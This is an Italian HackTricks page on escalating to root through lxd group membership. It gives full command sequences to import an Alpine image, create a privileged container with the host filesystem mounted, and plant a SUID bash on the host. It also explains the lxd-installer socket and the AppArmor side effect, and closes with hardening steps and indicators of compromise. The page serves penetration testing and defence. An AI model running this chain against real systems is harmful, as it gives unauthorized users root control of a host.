# <span class="translation-source-anchor" id="lxdlxc-group---privilege-escalation"></span>Gruppo lxd/lxc - Escalation dei privilegi

{{#include ../../../banners/hacktricks-training.md}}

L'appartenenza al gruppo di gestione LXD dell'host (normalmente _**lxd**_) può offrire un percorso verso root, consentendo il controllo completo del demone.<sup>[[1]](#references)</sup> Questo è lo stesso problema di confine di fiducia descritto per [socket di controllo del runtime](../../containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) e [mount host scrivibili](../../containers-namespaces/container-security/sensitive-host-mounts.md): l'accesso all'API di gestione può essere sufficiente anche quando il processo corrente non si trova già all'interno di un container.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ubuntu-lxd-installer-socket-activation"></span>Attivazione tramite socket di `lxd-installer` su Ubuntu

Non dare per scontato che appartenere al gruppo `lxd` sia innocuo solo perché lo snap LXD è assente. Su Ubuntu Server 24.04 e versioni successive, il pacchetto preinstallato `lxd-installer` espone `/run/lxd-installer.socket` come `root:lxd` con modalità `0660`. Una connessione attiva `lxd-installer@.service` come root, che installa lo snap LXD senza password sudo né autorizzazione polkit; alcune versioni del wrapper omettono anche la richiesta di conferma quando lo standard input non è un TTY.<sup>[[10]](#references)[[11]](#references)</sup>

Esamina sia l'appartenenza dell'account al gruppo sia il servizio attivato tramite socket:<sup>[[10]](#references)[[11]](#references)</sup>

```bash
id -nG
getent group lxd
stat -c '%A %U:%G %n' /run/lxd-installer.socket
systemctl cat lxd-installer.socket lxd-installer@.service
```

Un test autorizzato come membro del gruppo `lxd` può attivare il programma di installazione tramite il normale wrapper `lxc` oppure connettendosi direttamente al socket. Il secondo metodo dimostra che il vero confine di autorizzazione è l'ACL del socket Unix, non la richiesta del wrapper:<sup>[[10]](#references)[[11]](#references)</sup>

```bash
python3 -c 'import socket; s=socket.socket(socket.AF_UNIX); s.connect("/run/lxd-installer.socket"); s.send(b"x"); s.recv(1)'
lxc version
```

Una volta disponibile il demone, prosegui con le tecniche per i container privilegiati descritte di seguito.<sup>[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-without-internet"></span>Sfruttamento senza Internet

### <span class="translation-source-anchor" id="method-1"></span>Metodo 1

Puoi scaricare un'immagine Alpine da usare con LXD da un repository attendibile.
Il server di immagini LXD di Canonical pubblica build giornaliere: [https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/](https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/)
Scarica semplicemente sia **lxd.tar.xz** sia **rootfs.squashfs** dalla build più recente (il nome della directory corrisponde alla data).<sup>[[8]](#references)</sup>

In alternativa, puoi installare distrobuilder sul tuo computer seguendo le [istruzioni del progetto](https://github.com/lxc/distrobuilder).<sup>[[4]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
# Install requirements
sudo apt update
sudo apt install -y golang-go gcc debootstrap rsync gpg squashfs-tools git make build-essential libwin-hivex-perl wimtools genisoimage    

# Clone repo
mkdir -p $HOME/go/src/github.com/lxc/
cd $HOME/go/src/github.com/lxc/
git clone https://github.com/lxc/distrobuilder

# Make distrobuilder
cd ./distrobuilder
make

# Prepare the creation of alpine
mkdir -p $HOME/ContainerImages/alpine/
cd $HOME/ContainerImages/alpine/
wget https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml

# Create the container - Beware of architecture while compiling locally.
sudo $HOME/go/bin/distrobuilder build-incus alpine.yaml -o image.release=3.18 -o image.architecture=x86_64
```

Carica **incus.tar.xz** (**lxd.tar.xz** se hai scaricato i file dal server di immagini Canonical) e **rootfs.squashfs**, quindi importa l'immagine e crea un container.<sup>[[2]](#references)[[3]](#references)[[5]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
lxc image import lxd.tar.xz rootfs.squashfs --alias alpine

# Check the image is there
lxc image list

# Create the container
lxc init alpine privesc -c security.privileged=true

# List containers
lxc list

lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
```

> [!CAUTION]
> Se visualizzi questo errore _**Errore: nessun pool di archiviazione trovato. Crea un nuovo pool di archiviazione**_\
> Esegui **`lxd init`**, configura un pool di archiviazione predefinito, quindi **ripeti** il blocco di comandi precedente.<sup>[[2]](#references)</sup>

Infine, avvia il container e apri una shell root sul filesystem dell'host:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
lxc start privesc
lxc exec privesc /bin/sh
[email protected]:~# cd /mnt/root #Here is where the filesystem is mounted
```

Poiché l'UID 0 in questa istanza privilegiata non viene rimappato, può creare un payload SUID di proprietà dell'host tramite la root dell'host montata. In questo modo si completa il passaggio dal container all'host, invece di lasciare l'operatore in una shell del container:<sup>[[10]](#references)[[11]](#references)</sup>

```bash
# From the host, write the payload through the privileged container
lxc exec privesc -- /bin/sh -c 'cp /mnt/root/bin/bash /mnt/root/rootbash && chmod 4755 /mnt/root/rootbash'

# Execute on the host; -p prevents bash from dropping the SUID-derived EUID
/rootbash -p
id
```

Posiziona il payload su un filesystem che supporta SUID. Una partizione `/tmp` separata è spesso montata con l'opzione `nosuid` e potrebbe non essere visibile sotto un bind non ricorsivo della `/` dell'host; per questa dimostrazione è quindi più affidabile usare un percorso come `/rootbash` sul filesystem root dell'host.<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="method-2"></span>Metodo 2

Crea un'immagine Alpine e avviala con il flag `security.privileged=true`, che mappa la root del container sulla root dell'host; montando `/` si espone quindi il filesystem dell'host all'interno del container.<sup>[[1]](#references)[[7]](#references)[[9]](#references)</sup>

```bash
# build a simple alpine image
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sed -i 's,yaml_path="latest-stable/releases/$apk_arch/latest-releases.yaml",yaml_path="v3.8/releases/$apk_arch/latest-releases.yaml",' build-alpine
sudo ./build-alpine -a i686

# import the image
lxc image import ./alpine*.tar.gz --alias myimage # It's important doing this from YOUR HOME directory on the victim machine, or it might fail.

# before running the image, start and configure the lxd storage pool as default
lxd init

# run the image
lxc init myimage mycontainer -c security.privileged=true

# mount the /root into the image
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true
```

## <span class="translation-source-anchor" id="host-wide-apparmor-side-effect"></span>Effetto collaterale di AppArmor sull’intero host

L’avvio dello snap LXD può anche scrivere `/run/sysctl.d/zz-lxd.conf` e impostare sia `kernel.apparmor_restrict_unprivileged_userns` sia `kernel.apparmor_restrict_unprivileged_unconfined` su `0`. Questo indebolisce le restrizioni di Ubuntu sugli spazi dei nomi utente non privilegiati per tutti gli utenti locali: quando si valuta l’host, annotare i valori prima e dopo l’attivazione di LXD.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
cat /run/sysctl.d/zz-lxd.conf 2>/dev/null
sysctl kernel.apparmor_restrict_unprivileged_userns \
       kernel.apparmor_restrict_unprivileged_unconfined
```

## <span class="translation-source-anchor" id="audit-and-hardening"></span>Verifica e rafforzamento della sicurezza

Considerare l’appartenenza al gruppo `lxd` come un’autorizzazione root. La rimozione di un membro non necessario ha effetto nelle nuove sessioni di accesso; la rimozione di `lxd-installer` o la disattivazione del relativo socket eliminano solo il percorso di installazione su richiesta e **non** limitano un utente che può già raggiungere un demone LXD installato.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
getent group lxd
sudo gpasswd -d <user> lxd

# Only if on-demand LXD installation is not required
sudo systemctl mask --now lxd-installer.socket
# or: sudo apt purge lxd-installer
```

Tra gli indicatori utili di compromissione figurano le istanze LXD con `security.privileged=true`, i dispositivi disco il cui `source` è `/`, connessioni inattese a `/run/lxd-installer.socket`, nuovi file SUID e il passaggio da `1` a `0` dei sysctl AppArmor menzionati sopra.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
lxc list
lxc config show <instance> --expanded
find / -xdev -type f -perm -4000 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Come rafforzare la sicurezza di LXD](https://canonical.com/lxd/docs/latest/howto/security_harden/)
- [2] [Container e macchine virtuali LXD](https://ubuntu.com/server/docs/how-to/virtualisation/lxd/)
- [3] [Come copiare e importare immagini](https://canonical.com/lxd/docs/latest/howto/images_copy/)
- [4] [distrobuilder](https://github.com/lxc/distrobuilder)
- [5] [Come creare immagini con distrobuilder](https://github.com/lxc/distrobuilder/blob/main/doc/howto/build.md)
- [6] [Definizione dell’immagine Alpine](https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml)
- [7] [Script di compilazione lxd-alpine-builder](https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine)
- [8] [Server di immagini LXD](https://images.lxd.canonical.com/)
- [9] [Tipo: disco](https://canonical.com/lxd/docs/latest/reference/devices_disk/)
- [10] [Rapporto e PoC di STAR Labs sull’escalation dei privilegi tramite il gruppo LXD](https://github.com/star-sg/lxd-group-privesc-report)
- [11] [Il vecchio vino nel nuovo otre: il gruppo LXD, vecchio di dieci anni, riarmato per ottenere privilegi root](https://starlabs.sg/blog/2026/06-old-wine-in-a-new-bottle-a-decade-old-lxd-group-root-re-armed)

{{#include ../../../banners/hacktricks-training.md}}
